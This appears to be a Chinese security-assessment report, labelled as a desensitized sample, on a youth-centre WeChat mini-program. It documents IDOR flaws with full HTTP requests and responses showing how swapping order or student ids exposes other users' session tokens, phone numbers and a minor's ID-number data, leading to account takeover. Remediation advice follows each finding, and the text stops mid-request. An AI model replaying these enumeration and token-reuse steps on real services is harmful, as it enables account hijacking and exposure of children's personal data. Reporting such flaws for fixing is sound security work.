# 某青少年宫服务平台小程序（脱敏样例）

> 生成时间: 2026-11-21 21:03:56
> 目标: 某微信小程序（appid 已脱敏）

## 风险统计

- **严重**: 1
- **高危**: 4
- **中危**: 1
- **信息**: 1

## 发现详情

### 1. [严重] 活动订单详情 IDOR 泄露他人 access_token 导致完全账号接管

**漏洞描述:**

活动订单详情接口 activity/order_detail 未校验订单归属：普通用户 test 账号篡改 id 参数即可读取他人订单，响应中包含订单归属用户的 access_token 与 auth_key 明文。用泄露 token 调 user/index 成功返回受害者完整账户信息，实现完全账号接管。IDOR 跨订单系统性存在（id=21 与其他 id 均可遍历）。

**漏洞复现:**

1) 用 test 账号 token 调 GET /api/activity/order_detail?id=21&access_token=（已脱敏） id=21 归属 user_id=5641 （用户昵称已脱敏），非本人），返回 200 errcode:0 完整他人订单数据（phone=130****9651）+ 受害者 access_token=（已脱敏） 与 auth_key；
2) 用泄露 token 调 GET /api/user/index?access_token=（已脱敏） 200 errcode:0 用户 id=7537 昵称「（用户昵称已脱敏）」完整 userInfo（含 wechat_open_id）——账号接管链路复验成立。

_请求包_

```http
GET /api/activity/order_detail?id=21&access_token=（已脱敏） HTTP/1.1
Host: target3.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/8/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 11:58:01 GMT
content-type: application/json; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
strict-transport-security: max-age=31536000

{"errcode": 0, "data": {"id": 21, "order_sn": "A20241206184038812851", "daycode": 0, "user_id": 5641, "goods_amount": "0.00", "member_discount": "0.00", "coupon_discount": "0.00", "other_discount": "0.00", "all_discount": "0.00", "points_deduction": "0.00", "balance_pay": "0.00", "express_price": "0.00", "payable": "0.00", "user_coupon_id": 0, "pay_type": 4, "pay_model": "NO_PAY", "pay_status": 1, "pay_time": 1733481638, "status": 2, "create_time": "2024-12-06 18:40:38", "update_time": "1970-01-01 08:00:00", "remark": "", "username": "（用户昵称已脱敏）", "phone": "130****9651", "is_send": 1, "send_time": 1733481638, "is_confirm": 0, "confirm_time": 0, "is_cancel": 0, "cancel_time": 0, "is_recycle": 0, "is_comment": 0, "is_offline": 1, "is_sale": 0, "sale_time": 0, "apply_delete": 0, "is_delete": 0, "words": "", "buyer_lat": "0.000000", "buyer_lng": "0.000000", "limit_time": 1733481938, "activity_id": 3, "activity": {"id": 3, "cid": 16, "title": "某市青年夜校甜蜜茶语——奶茶甜品DIY", "cover": "https://img3.example.com/uploads/activityCover/20241123/s_（已脱敏）.jpg", "cover_id": 757, "share_cover": "https://img3.example.com/uploads/activityShare/20241123/s_（已脱敏）.jpg", "share_cover_id": 758, "price": "0.00", "stock": 20, "click": 13, "status": 1, "recom": 0, "create_time": "2024-11-23 10:56:13", "update_time": "2024-12-07 17:20:59", "desc": "", "content": "", "qrcode": "", "video_id": 0, "sort": 3, "confine_count": 20, "is_delete": 1, "activity_time": "[{\"open_time\":\"20:00:00\",\"close_time\":\"21:30:00\",\"times\":\"20:00:00-21:30:00\",\"stock\":\"20\",\"price\":0,\"times_id\":\"6\",\"open_hour\":\"20\"}]", "start_date": "2024-12-12", "end_date": "2024-12-12"}, "status_desc": "待使用", "detail": [{"id": 21, "order_id": 21, "times": "", "activity_id": 3, "times_id": 6, "num": 1, "booking_date": "2024-12-12", "price": "0.00", "amount": "0.00", "create_time": "2024-12-06 18:40:38", "is_delete": 0, "is_cancel": 0, "cancel_time": 0, "title": "某市青年夜校甜蜜茶语——奶茶甜品DIY 2024-12-12 20:00:00-21:30:00", "is_use": 0, "use_time": 0}], "num": 1, "user": {"id": 5641, "type": 1, "username": "", "password": "", "auth_key": "（已脱敏）", "access_token": "（已脱敏）", "expires_time": 1754662925, "create_time": "2024-01-31 22:31:41", "is_delete": 0, "wechat_open_id": "o（已脱敏）", "wechat_union_id": "", "nickname": "（用户昵称已脱敏）", "avatar_url": "https://thirdwx.qlogo.cn/mmopen/vi_32/（已脱敏）/132", "store_id": 0, "mch_id": 0, "is_distributor": 0, "parent_id": 0, "time": 0, "total_price": "0.00", "price": "0.00", "is_clerk": 0, "clerk_role": "", "we7_uid": 0, "shop_id": 0, "level": -1, "integral": 0, "total_integral": 0, "money": "0.00", "contact_way": null, "comments": null, "binding": null, "wechat_platform_open_id": "", "platform": 0, "update_time": "2025-08-08 20:22:05", "status": 1, "gender": 0, "province": "", "city": "", "country": "", "language": "zh_CN", "station_id": 0, "station_set": 0}, "payment": {"rest_time": -61780343}}}
```

_请求包_

```http
GET /api/activity/order_detail?id=23&access_token=（已脱敏） HTTP/1.1
Host: target3.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/8/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 11:52:24 GMT
content-type: application/json; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
strict-transport-security: max-age=31536000

{"errcode": 0, "data": {"id": 23, "order_sn": "A20251018163456304556", "daycode": 0, "user_id": 7537, "goods_amount": "0.00", "member_discount": "0.00", "coupon_discount": "0.00", "other_discount": "0.00", "all_discount": "0.00", "points_deduction": "0.00", "balance_pay": "0.00", "express_price": "0.00", "payable": "0.00", "user_coupon_id": 0, "pay_type": 4, "pay_model": "NO_PAY", "pay_status": 1, "pay_time": 1760776496, "status": 2, "create_time": "2025-10-18 16:34:56", "update_time": "1970-01-01 08:00:00", "remark": "", "username": "（用户昵称已脱敏）", "phone": "158****6121", "is_send": 1, "send_time": 1760776496, "is_confirm": 0, "confirm_time": 0, "is_cancel": 0, "cancel_time": 0, "is_recycle": 0, "is_comment": 0, "is_offline": 1, "is_sale": 0, "sale_time": 0, "apply_delete": 0, "is_delete": 0, "words": "", "buyer_lat": "0.000000", "buyer_lng": "0.000000", "limit_time": 1760776796, "activity_id": 4, "activity": {"id": 4, "cid": 16, "title": "青年夜校成人摩登舞", "cover": "https://target3.example.com/uploads/activityCover/20251018/s_（已脱敏）.jpg", "cover_id": 832, "share_cover": "https://target3.example.com/uploads/activityShare/20251018/s_（已脱敏）.jpg", "share_cover_id": 833, "price": "0.00", "stock": 20, "click": 3, "status": 0, "recom": 0, "create_time": "2025-10-18 16:32:27", "update_time": "2025-10-18 16:36:19", "desc": "", "content": "", "qrcode": "", "video_id": 0, "sort": 5, "confine_count": 20, "is_delete": 0, "activity_time": "[{\"open_time\":\"20:00:00\",\"close_time\":\"21:30:00\",\"times\":\"20:00:00-21:30:00\",\"stock\":\"20\",\"price\":0,\"times_id\":6,\"open_hour\":\"20\"}]", "start_date": "2025-10-23", "end_date": "2025-10-23"}, "status_desc": "待使用", "detail": [{"id": 23, "order_id": 23, "times": "", "activity_id": 4, "times_id": 6, "num": 1, "booking_date": "2025-10-23", "price": "0.00", "amount": "0.00", "create_time": "2025-10-18 16:34:56", "is_delete": 0, "is_cancel": 0, "cancel_time": 0, "title": "青年夜校成人摩登舞 2025-10-23 20:00:00-21:30:00", "is_use": 0, "use_time": 0}], "num": 1, "user": {"id": 7537, "type": 1, "username": "", "password": "", "auth_key": "（已脱敏）", "access_token": "（已脱敏）", "expires_time": 1793244469, "create_time": "2024-08-01 17:09:22", "is_delete": 0, "wechat_open_id": "o（已脱敏）", "wechat_union_id": "", "nickname": "（用户昵称已脱敏）", "avatar_url": "https://thirdwx.qlogo.cn/mmopen/vi_32/（已脱敏）/132", "store_id": 0, "mch_id": 0, "is_distributor": 0, "parent_id": 0, "time": 0, "total_price": "0.00", "price": "0.00", "is_clerk": 0, "clerk_role": "", "we7_uid": 0, "shop_id": 0, "level": -1, "integral": 0, "total_integral": 0, "money": "0.00", "contact_way": null, "comments": null, "binding": null, "wechat_platform_open_id": "", "platform": 0, "update_time": "2026-10-29 09:27:49", "status": 1, "gender": 0, "province": "", "city": "", "country": "", "language": "zh_CN", "station_id": 0, "station_set": 0}, "payment": {"rest_time": -34485148}}}
```

_请求包_

```http
GET /api/user/index?_uniacid=-1&_acid=-1&_version=1.0.0.9&_platform=wx HTTP/1.1
Host: target3.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/8/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 10:56:36 GMT
content-type: application/json; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
strict-transport-security: max-age=31536000

{"errcode": 101, "msg": "参数缺省"}
```

_请求包_

```http
GET /api/user/index?access_token=（已脱敏） HTTP/1.1
Host: target3.example.com
Cookie: auth_session_id=（已脱敏）; cookie_auth_session=1; cookie_passkey=1; uin=MjMzNDE1NzI1NA%3D%3D; key=（已脱敏）; pass_ticket=6%（已脱敏）%2BaSlTlo3TkFMPZTcTSGOznp4yo74gy%2BJqBoA%3D%3D
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/8/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 10:56:36 GMT
content-type: text/html; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
strict-transport-security: max-age=31536000
content-encoding: gzip

{"errcode": 0, "data": {"userInfo": {"id": 12734, "type": 1, "username": "", "password": "", "access_token": "（已脱敏）", "create_time": 1792218546, "is_delete": 0, "wechat_open_id": "o（已脱敏）", "wechat_union_id": "", "nickname": "test", "avatar_url": "https://thirdwx.qlogo.cn/mmopen/vi_32/（已脱敏）/132", "store_id": 0, "mch_id": 0, "is_distributor": 0, "parent_id": 0, "time": 0, "total_price": "0.00", "price": "0.00", "is_clerk": 0, "clerk_role": "", "we7_uid": 0, "shop_id": 0, "level": -1, "integral": 0, "total_integral": 0, "money": "0.00", "contact_way": null, "comments": null, "binding": null, "wechat_platform_open_id": "", "platform": 0, "status": 1, "gender": 0, "province": "", "city": "", "country": "", "language": "zh_CN", "station_id": 0, "station_set": 0}, "menus": [{"sign": "stadiums", "id": "msorder", "name": "我的订场", "open_type": "navigator", "url": "/pages/stadiums-order/stadiums-order", "tel": ""}, {"sign": "activity", "id": "address", "name": "活动门票", "open_type": "navigator", "url": "/pages/activity-order/activity-order", "tel": ""}, {"sign": "curriculum", "id": "address", "name": "我的课程", "open_type": "navigator", "url": "/pages/curriculum-order/curriculum-order", "tel": ""}, {"sign": "contact", "id": "supplier", "name": "客服电话", "open_type": "tel", "tel": "06682266986"}, {"sign": "contact", "id": "supplier", "name": "联系客服", "open_type": "contact", "tel": ""}], "tempIds": ["（已脱敏）", "（已脱敏）"]}}
```

_请求包_

```http
GET /api/user/index?access_token=（已脱敏） HTTP/1.1
Host: target3.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/8/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 10:58:35 GMT
content-type: application/json; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
strict-transport-security: max-age=31536000

{"errcode": 102, "msg": "用户不存在"}
```

_请求包_

```http
GET /api/user/index?access_token=（已脱敏） HTTP/1.1
Host: target3.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/8/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 10:58:35 GMT
content-type: application/json; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
strict-transport-security: max-age=31536000

{"errcode": 102, "msg": "用户不存在"}
```

_请求包_

```http
GET /api/user/index?access_token=（已脱敏） HTTP/1.1
Host: target3.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/8/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 11:29:14 GMT
content-type: text/html; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
strict-transport-security: max-age=31536000
content-encoding: gzip

{"errcode": 0, "data": {"userInfo": {"id": 1, "type": 1, "username": "", "password": "", "access_token": "（已脱敏）", "create_time": 1611799343, "is_delete": 0, "wechat_open_id": "o（已脱敏）", "wechat_union_id": "", "nickname": "（用户昵称已脱敏）", "avatar_url": "https://thirdwx.qlogo.cn/mmopen/vi_32/（已脱敏）/132", "store_id": 0, "mch_id": 0, "is_distributor": 0, "parent_id": 0, "time": 0, "total_price": "0.00", "price": "0.00", "is_clerk": 1, "clerk_role": "{\"stadiums\":1,\"activity\":1,\"curriculums\":1}", "we7_uid": 0, "shop_id": 0, "level": -1, "integral": 0, "total_integral": 0, "money": "0.00", "contact_way": null, "comments": null, "binding": null, "wechat_platform_open_id": "", "platform": 0, "status": 1, "gender": 1, "province": "广东", "city": "广州", "country": "中国", "language": "zh_CN", "station_id": 0, "station_set": 0}, "menus": [{"sign": "stadiums", "id": "msorder", "name": "我的订场", "open_type": "navigator", "url": "/pages/stadiums-order/stadiums-order", "tel": ""}, {"sign": "activity", "id": "address", "name": "活动门票", "open_type": "navigator", "url": "/pages/activity-order/activity-order", "tel": ""}, {"sign": "curriculum", "id": "address", "name": "我的课程", "open_type": "navigator", "url": "/pages/curriculum-order/curriculum-order", "tel": ""}, {"sign": "contact", "id": "supplier", "name": "客服电话", "open_type": "tel", "tel": "06682266986"}, {"sign": "contact", "id": "supplier", "name": "联系客服", "open_type": "contact", "tel": ""}, {"sign": "assistant", "id": "assistant", "name": "管理员", "open_type": "navigator", "url": "/pages/assistant/index/index", "tel": ""}], "tempIds": ["（已脱敏）", "（已脱敏）"]}}
```

_请求包_

```http
GET /api/user/index?access_token=（已脱敏） HTTP/1.1
Host: target3.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/8/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 12:06:15 GMT
content-type: text/html; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
strict-transport-security: max-age=31536000
content-encoding: gzip

{"errcode": 0, "data": {"userInfo": {"id": 7537, "type": 1, "username": "", "password": "", "access_token": "（已脱敏）", "create_time": 1722503362, "is_delete": 0, "wechat_open_id": "o（已脱敏）", "wechat_union_id": "", "nickname": "（用户昵称已脱敏）", "avatar_url": "https://thirdwx.qlogo.cn/mmopen/vi_32/（已脱敏）/132", "store_id": 0, "mch_id": 0, "is_distributor": 0, "parent_id": 0, "time": 0, "total_price": "0.00", "price": "0.00", "is_clerk": 0, "clerk_role": "", "we7_uid": 0, "shop_id": 0, "level": -1, "integral": 0, "total_integral": 0, "money": "0.00", "contact_way": null, "comments": null, "binding": null, "wechat_platform_open_id": "", "platform": 0, "status": 1, "gender": 0, "province": "", "city": "", "country": "", "language": "zh_CN", "station_id": 0, "station_set": 0}, "menus": [{"sign": "stadiums", "id": "msorder", "name": "我的订场", "open_type": "navigator", "url": "/pages/stadiums-order/stadiums-order", "tel": ""}, {"sign": "activity", "id": "address", "name": "活动门票", "open_type": "navigator", "url": "/pages/activity-order/activity-order", "tel": ""}, {"sign": "curriculum", "id": "address", "name": "我的课程", "open_type": "navigator", "url": "/pages/curriculum-order/curriculum-order", "tel": ""}, {"sign": "contact", "id": "supplier", "name": "客服电话", "open_type": "tel", "tel": "06682266986"}, {"sign": "contact", "id": "supplier", "name": "联系客服", "open_type": "contact", "tel": ""}], "tempIds": ["（已脱敏）", "（已脱敏）"]}}
```

**漏洞危害:**

遍历订单 id 可批量窃取全站用户 access_token/auth_key，无需密码或微信凭据即可完全接管任意账户（读取全部订单、个人信息、发起消费），属账户级最高危后果。

**修复建议:**

1) activity/order_detail 增加订单归属校验（order.user_id == 当前 token 用户 id）；2) 响应严禁返回 access_token/auth_key 等会话凭据字段；3) 全平台鉴权从 URL 参数迁移至 Authorization Header 并强制轮换存量 token；4) 已泄露 token 立即下线。

### 2. [高危] 场馆订单详情接口水平越权（IDOR）泄露他人订单与 access_token

**漏洞描述:**

场馆订单详情接口 stadium/order_detail 未校验订单归属：本人 token 篡改 id=1 读取到 user_id=1 他人订单（order_sn G20210129164920677459、（用户昵称已脱敏）、手机 139****8806），且内嵌完整 user 对象泄露他人 access_token=（已脱敏） 及 clerk_role 店员角色字段。对照动作：无凭证 GET stadium/order_list 返回 errcode:99，说明鉴权有效但归属校验缺失。

**漏洞复现:**

1) 无凭证调 GET /api/stadium/order_list 返回 errcode:99「没有相关订单」——鉴权有效性的对照基线；
2) 用 test 账号 token 调 GET /api/stadium/order_detail?id=1&access_token=（已脱敏） 200 errcode:0 user_id=1 他人订单（order_sn G20210129164920677459、（用户昵称已脱敏）、手机 139****8806）+ 内嵌 user 对象含他人 access_token=（已脱敏） 与 auth_key/clerk_role——水平越权读取任意订单并泄露会话凭据。

_请求包_

```http
GET /api/stadium/order_detail?id=1&access_token=（已脱敏） HTTP/1.1
Host: target3.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/8/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 11:25:15 GMT
content-type: application/json; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
strict-transport-security: max-age=31536000

{"errcode": 0, "data": {"id": 1, "order_sn": "G20210129164920677459", "daycode": 0, "user_id": 1, "goods_amount": "80.00", "member_discount": "0.00", "coupon_discount": "0.00", "other_discount": "0.00", "all_discount": "0.00", "points_deduction": "0.00", "balance_pay": "0.00", "express_price": "0.00", "payable": "80.00", "user_coupon_id": 0, "pay_type": 0, "pay_model": "", "pay_status": 0, "pay_time": 0, "status": 9, "create_time": "2021-01-29 16:49:20", "update_time": "1970-01-01 08:00:00", "remark": "", "username": "（用户昵称已脱敏）", "phone": "139****8806", "is_send": 0, "send_time": 0, "is_confirm": 0, "confirm_time": 0, "is_cancel": 1, "cancel_time": 1611912375, "is_recycle": 0, "is_comment": 0, "is_offline": 1, "is_sale": 0, "sale_time": 0, "apply_delete": 0, "is_delete": 0, "words": "", "buyer_lat": "0.000000", "buyer_lng": "0.000000", "limit_time": 1611910460, "stadium_id": 1, "eprint_times": 0, "last_eprint_time": 0, "stadiums": {"id": 1, "name": "羽毛球馆", "phone": "2266986、2262791", "address": "", "lng": "0.000000", "lat": "0.000000", "status": 1, "is_delete": 0, "update_time": "2022-11-11 11:08:35", "create_time": "2021-01-25 16:45:21", "sort": 0, "logo": "https://target3.example.com/uploads/logo/20250306/s_（已脱敏）.jpg", "logo_id": 784, "price_rules": ""}, "status_desc": "已取消", "detail": [{"id": 1, "order_id": 1, "times": "", "stadium_id": 1, "stadium_fields_id": 2, "stadium_time_id": 4, "weekday": 5, "booking_date": "2021-01-29", "price": "80.00", "amount": "80.00", "create_time": "2021-01-29 16:49:20", "is_delete": 0, "apply_delete": 0, "apply_time": 0, "is_cancel": 0, "cancel_time": 0, "cancel_reason": "", "title": "2号场2021-01-29 20:00-23:00", "is_use": 0, "use_time": 0, "check_code": "", "qrcode": "https://target3.example.com/uploads/qrcode/6a9e5faf2de56.jpeg", "use_desc": "待使用", "can_cancel": 0}], "num": 1, "user": {"id": 1, "type": 1, "username": "", "password": "", "auth_key": "（已脱敏）", "access_token": "（已脱敏）", "expires_time": 1792486344, "create_time": "2021-01-28 10:02:23", "is_delete": 0, "wechat_open_id": "o（已脱敏）", "wechat_union_id": "", "nickname": "（用户昵称已脱敏）", "avatar_url": "https://thirdwx.qlogo.cn/mmopen/vi_32/（已脱敏）/132", "store_id": 0, "mch_id": 0, "is_distributor": 0, "parent_id": 0, "time": 0, "total_price": "0.00", "price": "0.00", "is_clerk": 1, "clerk_role": "{\"stadiums\":1,\"activity\":1,\"curriculums\":1}", "we7_uid": 0, "shop_id": 0, "level": -1, "integral": 0, "total_integral": 0, "money": "0.00", "contact_way": null, "comments": null, "binding": null, "wechat_platform_open_id": "", "platform": 0, "update_time": "2026-10-20 14:52:24", "status": 1, "gender": 1, "province": "广东", "city": "广州", "country": "中国", "language": "zh_CN", "station_id": 0, "station_set": 0}, "payment": {"rest_time": -183349855}}}
```

**漏洞危害:**

遍历订单 id 可批量获取他人姓名、手机号、预订场次与 access_token；泄露的店员 clerk_role 凭据还可能被用于核销接口越权。

**修复建议:**

stadium/order_detail 系列接口增加归属校验；user 对象嵌套返回前剥离 access_token/auth_key/clerk_role 字段。

### 3. [高危] 课程学生信息接口水平越权（IDOR）泄露学生身份证等 PII 且不校验 token 有效性

**漏洞描述:**

课程学生信息接口 curriculum/student_detail 既不校验 token 有效性也不校验数据归属：用本人 token 篡改 id=1 返回他人学生完整档案（user_id=1 非本人 12734）：姓名张三、家长张无忌、手机 139****8806、身份证号 440***********10、生日、年级；且无效 token（+1 偏移）同样返回相同数据——可无凭证遍历 id 枚举全站学生身份证信息。对照动作：student_list 无凭证与带 token 返回完全相同（宽松鉴权模式）。

**漏洞复现:**

1) 对照：无凭证与带 token 调 GET /api/curriculum/student_list 均返回 errcode:1 student_list:[]（宽松鉴权）；
2) 用 test 账号 token 调 GET /api/curriculum/student_detail?id=1&access_token=（已脱敏） 200 errcode:0 他人学生档案（user_id=1，姓名张三、家长张无忌、手机 139****8806、身份证号 440***********10、生日、年级）；
3) 同请求把 token 末位 +1 变为无效值仍返回相同数据——token 校验与归属校验双重缺失。

_请求包_

```http
GET /api/curriculum/student_detail?id=1&access_token=（已脱敏） HTTP/1.1
Host: target3.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/8/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 11:09:56 GMT
content-type: application/json; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
strict-transport-security: max-age=31536000

{"errcode": 0, "data": {"id": 1, "user_id": 1, "student": "张三", "parent": "张无忌", "phone": "139****8806", "grades": "一年级", "is_delete": 0, "create_time": "2021-02-06 12:04:10", "update_time": "2022-06-26 19:55:36", "birthday": "1985-07-17", "gender": 1, "id_num": "440***********10"}}
```

_请求包_

```http
GET /api/curriculum/student_detail?id=1&access_token=（已脱敏） HTTP/1.1
Host: target3.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/8/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 11:09:56 GMT
content-type: application/json; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
strict-transport-security: max-age=31536000

{"errcode": 0, "data": {"id": 1, "user_id": 1, "student": "张三", "parent": "张无忌", "phone": "139****8806", "grades": "一年级", "is_delete": 0, "create_time": "2021-02-06 12:04:10", "update_time": "2022-06-26 19:55:36", "birthday": "1985-07-17", "gender": 1, "id_num": "440***********10"}}
```

**漏洞危害:**

业务对象为未成年学生，身份证号、家长姓名/手机号可被批量枚举，涉及未成年人个人信息保护合规风险。

**修复建议:**

student_detail 增加 student.user_id 归属校验与 token 有效性强校验；身份证等证件号默认脱敏返回。

### 4. [高危] 商城订单详情接口水平越权（IDOR）泄露姓名/手机号/收货地址

**漏洞描述:**

商城订单详情接口 order/detail 未校验订单归属：id=1 返回 user_id=2 陈良聪订单，泄露姓名、手机号 139****8806、收货地址「某市市茂南区人民政府…122」、经纬度、服务站电话 181****3951、配送商电话 189****8889。写操作对照：order/revoke?id=1 返回 errcode:404「此订单不存在」——写接口有归属校验，读写防御不一致；order/get_qrcode 运行时 404 调试页不可达。

**漏洞复现:**

1) 基线：用 test 账号 token 调 GET /api/order/order_list 返回 errcode:99「没有相关订单」（本人范围正常）；
2) 用 test 账号 token 调 GET /api/order/detail?id=1&access_token=（已脱敏） 200 errcode:0 他人订单（user_id=2 陈良聪 139****8806，收货地址/经纬度/服务站电话全量）——IDOR 确认；
3) 写操作对照：GET /api/order/revoke?id=1 返回 errcode:404「此订单不存在」（写接口有归属校验）。

_请求包_

```http
GET /api/order/order_list?access_token=（已脱敏） HTTP/1.1
Host: target3.example.com
Cookie: auth_session_id=（已脱敏）; cookie_auth_session=1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/8/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 12:23:33 GMT
content-type: application/json; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
strict-transport-security: max-age=31536000

{"errcode": 99, "msg": "没有相关订单"}
```

_请求包_

```http
GET /api/order/detail?id=21&access_token=（已脱敏） HTTP/1.1
Host: target3.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/8/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 12:23:01 GMT
content-type: application/json; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
strict-transport-security: max-age=31536000

{"errcode": 99, "msg": "没有订单", "data": null}
```

_请求包_

```http
GET /api/order/detail?id=100&access_token=（已脱敏） HTTP/1.1
Host: target3.example.com
